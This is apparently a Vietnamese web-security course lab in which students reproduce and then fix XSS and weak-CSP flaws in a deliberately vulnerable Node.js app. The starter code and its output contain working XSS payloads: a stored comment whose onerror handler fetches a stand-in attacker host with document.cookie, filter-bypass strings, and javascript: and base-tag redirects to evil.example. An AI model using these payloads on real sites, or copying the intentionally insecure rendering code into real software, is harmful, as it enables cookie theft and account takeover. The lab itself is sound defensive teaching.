<p>Cứ tưởng tượng CampusNotes giống một phòng tự học ở trường có 4 trạm bảng tin và một bác bảo vệ đứng cổng. Nhân viên trạm 1 ghim thẳng chữ sinh viên gõ vào ô tìm kiếm và thẻ bình luận lên bảng thông báo chính thức mà không lồng vào khung chữ thuần (Stored, Reflected và DOM XSS). Nhân viên trạm 2 cho tác giả gắn bảng tên bấm được có bẫy (<code>javascript:</code>), nhét thêm thẻ đi cửa sau (<code>{...extraProps}</code>) và bỏ phong bì JSON-LD không niêm phong khiến nội dung chọc thủng vỏ thẻ <code>&lt;script&gt;</code>. Nhân viên trạm 3 lấy chiếc kéo cắt đúng một nhát để lọc bài Markdown (bộ lọc regex lỗi) rồi sau đó lại dán thêm huy hiệu HTML thô lên bài. Còn bác bảo vệ ngoài cổng (CSP) thì treo bảng "ai viết giấy tay cũng cho chạy lệnh, ai muốn gửi dữ liệu đi đâu cũng được" (<code>'unsafe-inline'</code> và <code>default-src *</code>).</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-2-5-lab-a1.webp" alt="Minh hoạ dây chuyền phòng thủ XSS và CSP bốn tầng bảo vệ ứng dụng web: mã hoá đúng ngữ cảnh, chốt kiểm URL và JSON-LD cho React/Next.js, bộ lọc danh sách trắng cho HTML/Markdown và lá chắn Strict CSP dùng nonce."></p>
<p><em>Hình trên:</em> bốn trạm phòng thủ XSS bạn sẽ tự tay lắp cho CampusNotes trong bài lab này — mã hoá đầu ra theo đúng ngữ cảnh kèm điểm nhận DOM an toàn, bộ chốt kiểm URL/prop/JSON-LD cho React/Next.js, đường ống chuyển đổi Markdown sang HTML rồi làm sạch theo danh sách trắng, và lá chắn Strict CSP dùng nonce (số dùng một lần) kèm bộ lọc báo cáo vi phạm an toàn.</p>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Tìm kiếm, bình luận &amp; thông báo hash — Ba loại XSS (<a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1</a>)</div><div class="lz-nsub"><code>renderSearchAndCommentsUnsafe</code> nối thẳng <code>rawQuery</code> (Reflected XSS), bình luận đọc từ SQLite đã lưu bằng truy vấn tham số hoá (Stored XSS), và <code>location.hash</code> vào điểm nhận <code>innerHTML</code> mô phỏng (DOM-based XSS).</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Thẻ tác giả &amp; SEO SSR — Cửa thoát hiểm React/Next.js (<a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Bài 2.2</a>)</div><div class="lz-nsub"><code>renderAuthorCardUnsafe</code> cho lọt link ngụy trang <code>&#92;tJaVaScRiPt:</code> vào <code>href</code>, trải thẳng <code>extraProps</code> không tin cậy (tuồn lậu <code>onClick</code> và <code>dangerouslySetInnerHTML</code>), và nhúng thô <code>JSON.stringify</code> vào <code>&lt;script type="application/ld+json"&gt;</code>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Ghi chú Markdown — Regex lỗi, biến đổi hậu làm sạch &amp; DOM Clobbering (<a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Bài 2.3</a>)</div><div class="lz-nsub"><code>renderMarkdownNoteUnsafe</code> bị qua mặt bởi thẻ lồng <code>&lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;</code>, <code>&lt;details open ontoggle=...&gt;</code>, link Markdown <code>[nhãn](javascript:...)</code>, chiếm tên biến toàn cục <code>&lt;a id="APP_CONFIG"&gt;</code> (DOM Clobbering) và lỗi thay thế chuỗi <code>{{BADGE}}</code> mở lại HTML sống.</div></div></div>
  <div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Header phản hồi HTTP — CSP yếu gãy ở phòng tuyến thứ hai (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>)</div><div class="lz-nsub"><code>buildWeakCspHeader</code> mở <code>default-src *</code>, <code>'unsafe-inline'</code>, <code>'unsafe-eval'</code>, dùng danh sách tên miền dễ bị vượt bằng JSONP và bỏ trống <code>base-uri</code> lẫn <code>object-src</code> — khiến mã độc vừa chạy được vừa tuồn dữ liệu ra <code>https://baways.example</code>.</div></div></div>
</div>

<h3>Yêu cầu bài lab (làm theo thứ tự)</h3>
<p>Thực hiện lần lượt 6 yêu cầu dưới đây trên máy của bạn (Node.js 22.13+ chạy <code>node:sqlite</code> không cần cờ phụ; Node 22.5–22.12 thêm cờ <code>--experimental-sqlite</code>). Toàn bộ bài lab dùng module có sẵn của Node.js và SQLite trong bộ nhớ nên chạy y hệt nhau trên macOS, Linux và Windows mà không cần cài bất kỳ gói npm nào.</p>
<ol>
  <li><strong>Tái hiện đủ 4 nhóm lỗi XSS &amp; CSP cục bộ:</strong> chạy tệp khởi đầu <code>01-starter-lo-hong.mjs</code> và tận mắt thấy Reflected <code>&lt;svg onload=...&gt;</code>, Stored <code>&lt;img onerror=...&gt;</code> chui ra từ chính SQLite đã dùng câu lệnh tham số hoá, điểm nhận DOM <code>innerHTML</code>, link <code>JaVaScRiPt:</code> có ký tự tab, prop React bị tuồn lậu, cú phá thẻ <code>&lt;/script&gt;</code> trong JSON-LD, thẻ <code>&lt;script&gt;alert("NESTED_BYPASS")&lt;/script&gt;</code> tự lắp ghép lại sau khi regex cắt nhầm, lỗi thay thế <code>{{BADGE}}</code> và đủ 4 pha vượt CSP yếu. Lưu ý vì sao XSS vẫn cực nguy hiểm dù cookie phiên đã gắn cờ <code>HttpOnly</code>: bằng <strong>Session Riding (mượn phiên)</strong>, mã JavaScript chèn vào cứ gọi thẳng API bằng chính cookie của nạn nhân trong trình duyệt (chẳng cần đọc <code>document.cookie</code>).</li>
  <li><strong>Vá Stored, Reflected và DOM XSS (<code>renderSearchAndCommentsSafe</code>):</strong> giữ nguyên văn bản thô gốc trong SQLite (không mã hoá kép lúc ghi vào CSDL), chỉ mã hoá HTML (<code>&amp;</code>, <code>&lt;</code>, <code>&gt;</code>, <code>"</code>, <code>'</code>) đúng lúc xuất ra HTML, và đưa <code>location.hash</code> vào điểm nhận văn bản mô phỏng (<code>domNoticeTextNode</code>). Vì bài lab chạy bằng Node.js thuần không có DOM trình duyệt thật, Test #2 kiểm chứng <code>renderedHtmlPreview</code> khớp đúng chuỗi đã thoát và không còn thẻ HTML sống nào — còn trên trình duyệt thật, bạn bắt buộc phải gán trực tiếp <code>el.textContent = decodeURIComponent(location.hash.slice(1))</code> (bọc trong <code>try/catch</code>), tuyệt đối không dùng <code>innerHTML</code>.</li>
  <li><strong>Khoá các cửa thoát hiểm React/Next.js (<code>safeHref</code>, <code>safeJsonLd</code>, <code>renderAuthorCardAndJsonLdSafe</code>):</strong> chuẩn hoá URL theo đúng quy tắc WHATWG URL (cắt ký tự điều khiển C0 và dấu cách ở hai đầu, xoá ký tự tab/LF/CR ở mọi vị trí), chỉ cho phép <code>http:</code>, <code>https:</code>, <code>mailto:</code>, đường dẫn tương đối bắt đầu bằng đúng một dấu gạch chéo (<code>/^&#92;/(?![/&#92;&#92;])/</code>, chặn cả <code>//</code> lẫn <code>/&#92;</code>) và neo <code>#anchor</code> đơn giản; lọc <code>extraProps</code> qua danh sách trắng chặt (<code>className</code>, <code>title</code>, <code>aria-label</code>); tự gắn <code>target="_blank"</code> và <code>rel="noopener noreferrer"</code> cho link ngoài; và thoát <code>&lt;</code>, <code>&gt;</code>, <code>&amp;</code>, <code>U+2028</code>, <code>U+2029</code> trong JSON-LD nhưng vẫn giữ nguyên chuỗi JSON hợp lệ.</li>
  <li><strong>Sửa đường ống làm sạch Markdown &amp; HTML (<code>renderMarkdownNoteSafe</code>):</strong> chuyển đổi Markdown sang HTML <em>trước</em>, sau đó đưa HTML qua bộ làm sạch theo danh sách trắng (allowlist — chỉ giữ thẻ định dạng an toàn và <code>&lt;a href&gt;</code> đã lọc qua <code>safeHref</code> kèm <code>rel="noopener noreferrer ugc nofollow"</code>), tước bỏ toàn bộ <code>id</code>/<code>name</code>/<code>style</code>/<code>on*</code> trong hàm lab để chặn DOM Clobbering và sự kiện kịch bản (trên DOMPurify bản production, dùng <code>SANITIZE_NAMED_PROPS: true</code> để tự thêm tiền tố <code>user-content-</code> cho <code>id</code>/<code>name</code>, hoặc <code>FORBID_ATTR: ['id', 'name']</code> nếu muốn xoá hẳn), rồi trả kết quả ngay lập tức — <strong>không sửa chuỗi HTML sau bước làm sạch</strong>.</li>
  <li><strong>Dựng Strict CSP &amp; bộ lọc báo cáo vi phạm an toàn (<code>createStrictCsp</code>, <code>evaluateCspAttempt</code>, <code>sanitizeCspReport</code>):</strong> sinh nonce ngẫu nhiên 128-bit riêng cho từng request (<code>crypto.randomBytes(16).toString('base64')</code>), phát đủ <code>default-src 'none'</code>, <code>script-src 'nonce-...' 'strict-dynamic'</code>, <code>style-src 'self' 'nonce-...'</code>, <code>connect-src 'self'</code>, <code>object-src 'none'</code>, <code>base-uri 'none'</code>, <code>form-action 'self'</code>, <code>frame-ancestors 'none'</code>, hỗ trợ Trusted Types và chế độ <code>Report-Only</code>; loại bỏ nhiễu từ tiện ích trình duyệt (<code>chrome-extension:</code>, <code>moz-extension:</code>) và cắt sạch query token/fragment trong <code>document-uri</code>, <code>blocked-uri</code> trước khi ghi log.</li>
  <li><strong>Export đủ 8 hàm và vượt qua bộ chấm 10 điểm tự động:</strong> vì <code>01-starter-lo-hong.mjs</code> là script demo chạy thẳng (không <code>export</code> hàm nào), hãy tạo tệp <code>chay/sec-2-5-lab/my-fix.mjs</code> từ khung khởi đầu dưới đây và <code>export</code> đúng 8 hàm mà bộ chấm nhập vào:
    <code>renderSearchAndCommentsSafe</code>, <code>safeHref</code>, <code>safeJsonLd</code>, <code>renderAuthorCardAndJsonLdSafe</code>, <code>renderMarkdownNoteSafe</code>, <code>createStrictCsp</code>, <code>evaluateCspAttempt</code> và <code>sanitizeCspReport</code>.
    Sau đó đổi dòng 18 của <code>03-bo-test-cham-diem.mjs</code> thành <code>} from './my-fix.mjs';</code>, chạy <code>node --test</code> và đạt trọn <strong>10/10 bài test xanh</strong> (0 lỗi).</li>
</ol>

<p><strong>Khung khởi đầu (skeleton) cho <code>chay/sec-2-5-lab/my-fix.mjs</code></strong> (liệt kê đủ 8 chữ ký hàm và đúng cấu trúc giá trị trả về mà <code>03-bo-test-cham-diem.mjs</code> kiểm chứng):</p>
<pre><code class="language-javascript"><span class="tok-comment">// Lưu thành chay/sec-2-5-lab/my-fix.mjs — tự viết từng TODO rồi chạy 03-bo-test-cham-diem.mjs</span>
<span class="tok-comment">// Trả về: { searchBanner: string, commentList: string, domNoticeTextNode: { sink: 'textContent', text: string, renderedHtmlPreview: string } }</span>
export function renderSearchAndCommentsSafe(conn, { rawQuery = '', rawHash = '' } = {}) { throw new Error('TODO'); }
<span class="tok-comment">// Trả về: chuỗi URL an toàn đã chuẩn hoá (hoặc '#' khi bị chặn)</span>
export function safeHref(rawUrl) { throw new Error('TODO'); }
<span class="tok-comment">// Trả về: chuỗi JSON đã thoát &lt;, &gt;, &amp;, U+2028, U+2029 thành &#92;uXXXX</span>
export function safeJsonLd(data) { throw new Error('TODO'); }
<span class="tok-comment">// Trả về: { safeUrl: string, linkHtml: string, jsonLdTag: string }</span>
export function renderAuthorCardAndJsonLdSafe(author, extraProps = {}, seoData = {}) { throw new Error('TODO'); }
<span class="tok-comment">// Trả về: chuỗi HTML đã làm sạch theo allowlist (render Markdown trước, không sửa hậu làm sạch)</span>
export function renderMarkdownNoteSafe(rawMarkdown) { throw new Error('TODO'); }
<span class="tok-comment">// Trả về: { headerName: string, headerValue: string, nonce: string }</span>
export function createStrictCsp({ nonce, reportOnly = false, reportEndpoint = '/api/csp-report', trustedTypesPolicy = 'dompurify-policy' } = {}) { throw new Error('TODO'); }
<span class="tok-comment">// Trả về: { allowed: boolean, reason: string }</span>
export function evaluateCspAttempt(cspHeader, attempt) { throw new Error('TODO'); }
<span class="tok-comment">// Trả về: { documentUri, violatedDirective, blockedUri, scriptSample } hoặc null nếu là nhiễu extension</span>
export function sanitizeCspReport(rawPayload) { throw new Error('TODO'); }</code></pre>

<h3>Mã khởi đầu — chạy thật để thấy cả 4 lỗ hổng XSS đánh sập CampusNotes</h3>
<p>Tạo tệp <code>chay/sec-2-5-lab/01-starter-lo-hong.mjs</code> theo mã dưới đây và chạy <code>node chay/sec-2-5-lab/01-starter-lo-hong.mjs</code>. Hãy chú ý một chi tiết rất thật: bình luận được chèn vào SQLite bằng câu lệnh tham số hoá (<code>?</code>) — tức SQL injection đã bị chặn hoàn toàn — nhưng Stored XSS vẫn phát nổ ngon lành khi đọc dữ liệu đó ra HTML.</p>

<pre><code class="language-javascript"><span class="tok-comment">// Lưu thành chay/sec-2-5-lab/01-starter-lo-hong.mjs</span>
<span class="tok-comment">// Chạy: node chay/sec-2-5-lab/01-starter-lo-hong.mjs</span>
<span class="tok-comment">// Ứng dụng khởi đầu Lab 2: "CampusNotes" — cố ý cài lỗ hổng (CHỈ CHẠY CỤC BỘ).</span>
import { DatabaseSync } from 'node:sqlite';

<span class="tok-comment">// --- Dựng CSDL SQLite cô lập trong bộ nhớ (không tạo rác trên ổ đĩa) ---</span>
const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE comments (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    author TEXT NOT NULL,
    body TEXT NOT NULL
  );
&#96;);

<span class="tok-comment">// Câu lệnh INSERT tham số hoá chặn SQLi, NHƯNG KHÔNG chặn Stored XSS!</span>
const insertComment = db.prepare('INSERT INTO comments (author, body) VALUES (?, ?)');
insertComment.run('minh_se', 'Great summary of HTTP headers!');
insertComment.run(
  'attacker_01',
  'Check my notes &lt;img src=x onerror="fetch(&#92;'https://baways.example/steal?c=&#92;'+document.cookie)"&gt;'
);

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// LỖI 1 (Bài 2.1): Stored XSS + Reflected XSS + DOM-based XSS</span>
<span class="tok-comment">// =========================================================================</span>
function renderSearchAndCommentsUnsafe(conn, { rawQuery = '', rawHash = '' }) {
  const rows = conn.prepare('SELECT id, author, body FROM comments ORDER BY id').all();
  <span class="tok-comment">// Reflected XSS: nối thẳng chuỗi tìm kiếm từ URL vào HTML</span>
  const searchBanner = &#96;&lt;div class="banner"&gt;Results for: &#36;{rawQuery}&lt;/div&gt;&#96;;
  <span class="tok-comment">// Stored XSS: nối thẳng dòng đọc từ CSDL vào HTML mà không mã hoá</span>
  const commentList = rows
    .map((r) =&gt; &#96;&lt;li&gt;&lt;strong&gt;&#36;{r.author}:&lt;/strong&gt; &#36;{r.body}&lt;/li&gt;&#96;)
    .join('&#92;n');
  <span class="tok-comment">// DOM-based XSS (mô phỏng điểm nhận trình duyệt): đổ location.hash vào innerHTML</span>
  const hashText = rawHash.startsWith('#') ? rawHash.slice(1) : rawHash;
  const domNoticeInnerHtml = &#96;&lt;div id="notice"&gt;&#36;{decodeURIComponent(hashText)}&lt;/div&gt;&#96;;
  return { searchBanner, commentList, domNoticeInnerHtml };
}

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// LỖI 2 (Bài 2.2): Cửa thoát hiểm React / Next.js</span>
<span class="tok-comment">// - Không kiểm tra giao thức href (javascript: / // / /&#92;)</span>
<span class="tok-comment">// - Trải prop không lọc ({...extraProps})</span>
<span class="tok-comment">// - Nhúng thô JSON.stringify vào &lt;script type="application/ld+json"&gt;</span>
<span class="tok-comment">// =========================================================================</span>
function renderAuthorCardUnsafe(author, extraProps = {}, seoData = {}) {
  <span class="tok-comment">// Mô phỏng &lt;a href={author.website} {...extraProps}&gt;{author.name}&lt;/a&gt;</span>
  const mergedProps = { href: author.website, ...extraProps };
  const dangerousKeys = Object.keys(mergedProps).filter(
    (k) =&gt; k === 'dangerouslySetInnerHTML' || /^on/i.test(k)
  );
  const linkHtml = &#96;&lt;a href="&#36;{mergedProps.href}"&gt;&#36;{author.name}&lt;/a&gt;&#96;;
  <span class="tok-comment">// Mô phỏng SSR JSON-LD trên Next.js mà không thoát dấu '&lt;'</span>
  const jsonLdTag = &#96;&lt;script type="application/ld+json"&gt;&#36;{JSON.stringify(seoData)}&lt;/script&gt;&#96;;
  return { linkHtml, dangerousKeys, jsonLdTag };
}

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// LỖI 3 (Bài 2.3): Bộ lọc Regex lỗi + Markdown XSS + Biến đổi sau làm sạch + DOM Clobbering</span>
<span class="tok-comment">// =========================================================================</span>
function renderMarkdownNoteUnsafe(rawMarkdown) {
  <span class="tok-comment">// Regex danh sách đen ngây thơ chỉ xoá đúng cặp &lt;script&gt;...&lt;/script&gt;</span>
  let html = rawMarkdown.replace(/&lt;script[&#92;s&#92;S]*?&lt;&#92;/script&gt;/gi, '');
  <span class="tok-comment">// Chuyển link Markdown mà không kiểm tra giao thức URL</span>
  html = html.replace(/&#92;[([^&#92;]]+)&#92;]&#92;(([^)]+)&#92;)/g, '&lt;a href="$2"&gt;$1&lt;/a&gt;');
  <span class="tok-comment">// Chuyển **chữ đậm**</span>
  html = html.replace(/&#92;*&#92;*([^*]+)&#92;*&#92;*/g, '&lt;strong&gt;$1&lt;/strong&gt;');
  <span class="tok-comment">// Thay thế chuỗi SAU khi lọc ("smart token") vô tình mở lại thẻ HTML sống</span>
  html = html.replace(/&#92;{&#92;{BADGE&#92;}&#92;}/g, '&lt;img src=x onerror=alert("POST_MUTATION")&gt;');
  return html;
}

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// LỖI 4 (Bài 2.4): CSP danh sách tên miền yếu có 'unsafe-inline'</span>
<span class="tok-comment">// =========================================================================</span>
function buildWeakCspHeader() {
  return "default-src *; script-src 'self' 'unsafe-inline' 'unsafe-eval' https://cdn.example; style-src 'self' 'unsafe-inline'";
}

function simulateWeakCspCheck(header, attempt) {
  <span class="tok-comment">// Bộ đánh giá giảng dạy rút gọn minh hoạ vì sao chỉ thị yếu bị vượt</span>
  if (attempt.kind === 'inline-script' &amp;&amp; header.includes("'unsafe-inline'")) {
    return { allowed: true, reason: "ALLOWED: 'unsafe-inline' lets injected inline scripts run" };
  }
  if (attempt.kind === 'external-script' &amp;&amp; header.includes(attempt.origin)) {
    return { allowed: true, reason: &#96;ALLOWED: host allowlist trusts &#36;{attempt.origin} (JSONP bypass)&#96; };
  }
  if (attempt.kind === 'base-tag' &amp;&amp; !header.includes('base-uri')) {
    return { allowed: true, reason: 'ALLOWED: missing base-uri permits &lt;base href&gt; hijacking' };
  }
  if (attempt.kind === 'connect' &amp;&amp; header.includes('default-src *')) {
    return { allowed: true, reason: 'ALLOWED: default-src * lets stolen data exfiltrate anywhere' };
  }
  return { allowed: false, reason: 'BLOCKED' };
}

try {
  console.log('=== [1] THREE KINDS OF XSS (Stored + Reflected + DOM-based) ===');
  const xssOut = renderSearchAndCommentsUnsafe(db, {
    rawQuery: '"&gt;&lt;svg onload=alert("REFLECTED")&gt;',
    rawHash: '#%3Cimg%20src=x%20onerror=alert(%22DOM_XSS%22)%3E',
  });
  console.log('Reflected banner:', xssOut.searchBanner);
  console.log('Stored comments:&#92;n' + xssOut.commentList);
  console.log('DOM sink (innerHTML):', xssOut.domNoticeInnerHtml);

  console.log('&#92;n=== [2] REACT / NEXT.JS ESCAPE HATCHES ===');
  const cardOut = renderAuthorCardUnsafe(
    { name: 'An Nguyen', website: ' &#92;tJaVaScRiPt:alert("HREF_XSS")' },
    { onClick: 'stealSession()', dangerouslySetInnerHTML: { __html: '&lt;img src=x onerror=alert(1)&gt;' } },
    { title: 'Week 2 Notes', author: '&lt;/script&gt;&lt;img src=x onerror=alert("JSONLD_BREAKOUT")&gt;' }
  );
  console.log('Unsafe link HTML:', cardOut.linkHtml);
  console.log('Smuggled dangerous React props:', cardOut.dangerousKeys);
  console.log('Broken SSR JSON-LD tag:', cardOut.jsonLdTag);

  console.log('&#92;n=== [3] BROKEN MARKDOWN / REGEX SANITISER ===');
  const mdInput = [
    '**Summary** &lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;alert("NESTED_BYPASS")&lt;/scr&lt;script&gt;&lt;/script&gt;ipt&gt;',
    '&lt;details open ontoggle=alert("REGEX_BYPASS")&gt;Click&lt;/details&gt;',
    '[Download slides](javascript:document.location="https://evil.example/phish")',
    '&lt;a id="APP_CONFIG" href=&quot;https://evil.example/api&quot;&gt;clobber&lt;/a&gt;',
    'Status: {{BADGE}}',
  ].join('&#92;n');
  console.log(renderMarkdownNoteUnsafe(mdInput));

  console.log('&#92;n=== [4] WEAK CSP FAILS AS SECOND LINE OF DEFENCE ===');
  const weakCsp = buildWeakCspHeader();
  console.log('Weak CSP:', weakCsp);
  const probes = [
    { kind: 'inline-script', label: 'Injected &lt;script&gt;steal()&lt;/script&gt;' },
    { kind: 'external-script', origin: 'https://cdn.example', label: 'JSONP &lt;script src="https://cdn.example/jsonp?cb=alert"&gt;' },
    { kind: 'base-tag', label: 'Injected &lt;base href=&quot;https://evil.example/&quot;&gt;' },
    { kind: 'connect', origin: 'https://baways.example', label: 'fetch("https://baways.example/exfil")' },
  ];
  for (const p of probes) {
    const res = simulateWeakCspCheck(weakCsp, p);
    console.log(&#96;- &#36;{p.label} =&gt; &#36;{res.reason}&#96;);
  }
} finally {
  db.close();
}</code></pre>

<div class="out">=== [1] THREE KINDS OF XSS (Stored + Reflected + DOM-based) ===
Reflected banner: &lt;div class="banner"&gt;Results for: "&gt;&lt;svg onload=alert("REFLECTED")&gt;&lt;/div&gt;
Stored comments:
&lt;li&gt;&lt;strong&gt;minh_se:&lt;/strong&gt; Great summary of HTTP headers!&lt;/li&gt;
&lt;li&gt;&lt;strong&gt;attacker_01:&lt;/strong&gt; Check my notes &lt;img src=x onerror="fetch('https://baways.example/steal?c='+document.cookie)"&gt;&lt;/li&gt;
DOM sink (innerHTML): &lt;div id="notice"&gt;&lt;img src=x onerror=alert("DOM_XSS")&gt;&lt;/div&gt;

=== [2] REACT / NEXT.JS ESCAPE HATCHES ===
Unsafe link HTML: &lt;a href=" 	JaVaScRiPt:alert("HREF_XSS")"&gt;An Nguyen&lt;/a&gt;
Smuggled dangerous React props: [ 'onClick', 'dangerouslySetInnerHTML' ]
Broken SSR JSON-LD tag: &lt;script type="application/ld+json"&gt;{"title":"Week 2 Notes","author":"&lt;/script&gt;&lt;img src=x onerror=alert(&#92;"JSONLD_BREAKOUT&#92;")&gt;"}&lt;/script&gt;

=== [3] BROKEN MARKDOWN / REGEX SANITISER ===
&lt;strong&gt;Summary&lt;/strong&gt; &lt;script&gt;alert("NESTED_BYPASS")&lt;/script&gt;
&lt;details open ontoggle=alert("REGEX_BYPASS")&gt;Click&lt;/details&gt;
&lt;a href="javascript:document.location="https://evil.example/phish""&gt;Download slides&lt;/a&gt;
&lt;a id="APP_CONFIG" href=&quot;https://evil.example/api&quot;&gt;clobber&lt;/a&gt;
Status: &lt;img src=x onerror=alert("POST_MUTATION")&gt;

=== [4] WEAK CSP FAILS AS SECOND LINE OF DEFENCE ===
Weak CSP: default-src *; script-src 'self' 'unsafe-inline' 'unsafe-eval' https://cdn.example; style-src 'self' 'unsafe-inline'
- Injected &lt;script&gt;steal()&lt;/script&gt; =&gt; ALLOWED: 'unsafe-inline' lets injected inline scripts run
- JSONP &lt;script src="https://cdn.example/jsonp?cb=alert"&gt; =&gt; ALLOWED: host allowlist trusts https://cdn.example (JSONP bypass)
- Injected &lt;base href=&quot;https://evil.example/&quot;&gt; =&gt; ALLOWED: missing base-uri permits &lt;base href&gt; hijacking
- fetch("https://baways.example/exfil") =&gt; ALLOWED: default-src * lets stolen data exfiltrate anywhere</div>

<p>Hãy nhìn thật kỹ mục <code>[3]</code> ở trên: khi regex chạy một lượt cắt bỏ cặp <code>&lt;script&gt;&lt;/script&gt;</code> nằm ở giữa chuỗi <code>&lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;</code>, hai mảnh còn lại lập tức ghép khớp với nhau thành nguyên thẻ <code>&lt;script&gt;alert("NESTED_BYPASS")&lt;/script&gt;</code> sống sờ sờ! Trong khi đó, <code>&lt;details open ontoggle=...&gt;</code> đi thẳng qua bộ lọc vì chẳng hề chứa chữ <code>script</code>, còn chính sách CSP yếu ở mục <code>[4]</code> vẫy tay cho cả bốn mũi tấn công đi qua.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Mã hoá kép lúc ghi vào CSDL hoặc vá chắp bằng cách thêm một vòng regex danh sách đen nữa.</strong> Phản xạ vội rất hay gặp trong sprint là đem thoát thực thể HTML <em>ngay trước khi</em> <code>INSERT</code> vào SQLite/PostgreSQL (làm hỏng dữ liệu gốc thành <code>&amp;amp;quot;</code> trên app di động, JSON API và tìm kiếm) hoặc chồng thêm regex kiểu <code>replace(/onerror|onload|javascript:/gi, '')</code>. Cả hai đều sai: mã hoá HTML thuộc về biên xuất HTML; làm sạch Markdown/HTML phải phân tích cú pháp theo danh sách trắng (production dùng <code>DOMPurify</code> / <code>sanitize-html</code>) và tuyệt đối không sửa chuỗi HTML sau bước làm sạch; còn kiểm tra URL phải chuẩn hoá ký tự điều khiển C0/tab/xuống dòng trước khi đối chiếu danh sách giao thức cho phép.</p></div>

<p><strong>Bảng tra nhanh mã hoá theo ngữ cảnh (context-aware encoding):</strong> <code>escapeHtml()</code> chỉ an toàn cho văn bản HTML và thuộc tính HTML <em>có dấu nháy</em> — tuyệt đối <strong>không</strong> dùng được để chèn dữ liệu vào chuỗi JavaScript hay chặn giao thức URL độc. Hãy chọn đúng bộ mã hoá theo từng điểm nhận (xem đầy đủ trong <a href="https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">OWASP XSS Prevention Cheat Sheet</a>):</p>
<table>
  <thead>
    <tr><th>Ngữ cảnh xuất</th><th>Ví dụ điểm nhận</th><th>Cách mã hoá / phòng thủ đúng</th><th>Vì sao <code>escapeHtml</code> một mình sẽ thua</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Văn bản HTML (HTML text)</strong></td><td><code>&lt;p&gt;DATA&lt;/p&gt;</code></td><td>Thoát <code>&amp; &lt; &gt; " '</code> (hoặc dùng <code>el.textContent</code> / JSX <code>{data}</code>)</td><td>Đúng ngữ cảnh — trình duyệt giải mã thực thể thành chữ thuần</td></tr>
    <tr><td><strong>Thuộc tính có dấu nháy</strong></td><td><code>&lt;input value="DATA"&gt;</code></td><td>Luôn bọc thuộc tính trong dấu nháy (<code>"..."</code> hoặc <code>'...'</code>) + thoát HTML</td><td>Thuộc tính không dấu nháy (<code>value=DATA</code>) bị thoát ra chỉ bằng dấu cách (<code>x onfocus=alert(1)</code>)</td></tr>
    <tr><td><strong>Chuỗi JS / <code>&lt;script&gt;</code> inline</strong></td><td><code>&lt;script&gt;const s = "DATA"&lt;/script&gt;</code> hoặc JSON-LD</td><td>Truyền qua thuộc tính <code>data-*</code> + <code>JSON.parse</code>, hoặc <code>JSON.stringify</code> + thoát <code>&lt; &gt; &amp; U+2028/2029</code> (<code>&#92;u003c</code>)</td><td>Thực thể HTML kiểu <code>&amp;quot;</code> không được giải mã trong <code>&lt;script&gt;</code> và không chặn được phá ngoặc hay <code>&lt;/script&gt;</code></td></tr>
    <tr><td><strong>URL (<code>href</code> / query)</strong></td><td><code>&lt;a href="URL"&gt;</code> hoặc <code>?q=DATA</code></td><td>Danh sách trắng giao thức (<code>safeHref</code>: <code>https:</code>, <code>http:</code>, <code>mailto:</code>, đường dẫn một dấu <code>/</code>) + <code>encodeURIComponent()</code> cho tham số query</td><td><code>javascript:alert(1)</code> không chứa ký tự nào trong <code>&amp; &lt; &gt; " '</code> nên <code>escapeHtml</code> cho chạy nguyên xi</td></tr>
  </tbody>
</table>

<h3>Gợi ý theo 3 bậc — mở dần từng bậc khi thật sự kẹt</h3>
<p>Hãy tự viết bản vá trong <code>chay/sec-2-5-lab/my-fix.mjs</code> trước. Thật sự bí mới đọc Bậc 1, rồi Bậc 2, rồi mới tới Bậc 3 trước khi xem lời giải tham khảo.</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Gợi ý Bậc 1 · Hướng nghĩ</span><span class="lz-t">Khoá từng biên theo đúng ngữ cảnh xuất ra</span><span class="lz-d">Chữ thường đặt trong HTML cần thoát đủ 5 ký tự đặc biệt; văn bản DOM cần điểm nhận <code>textContent</code> (không phải <code>innerHTML</code>); URL cần danh sách trắng giao thức; prop React cần danh sách trắng tên khoá; JSON-LD cần thoát <code>&lt;</code> thành <code>&#92;u003c</code>; Markdown phải render sang HTML <em>trước</em> khi làm sạch; và CSP phải dùng nonce mật mã + <code>'strict-dynamic'</code> thay vì danh sách tên miền.</span></div>
  <div class="lz-step"><span class="lz-k">Gợi ý Bậc 2 · Chi tiết dễ sót</span><span class="lz-t">Soi kỹ các ca biên hay bị trượt trong từng hàm</span><span class="lz-d">Trong <code>safeHref</code>, cắt <code>[&#92;u0000-&#92;u0020]</code> ở hai đầu và xoá <code>[&#92;u0009&#92;u000A&#92;u000D]</code> ở mọi vị trí trước khi gọi <code>new URL()</code>, và kiểm đường dẫn tương đối bằng <code>/^&#92;/(?![/&#92;&#92;])/</code> để chặn luôn cả <code>//evil.example</code> lẫn <code>/&#92;evil.example</code>. Trong <code>renderMarkdownNoteSafe</code>, tước bỏ thuộc tính <code>id</code> và <code>name</code> trên mọi thẻ để chặn DOM Clobbering và tuyệt đối không chạy <code>.replace()</code> sau bước làm sạch.</span></div>
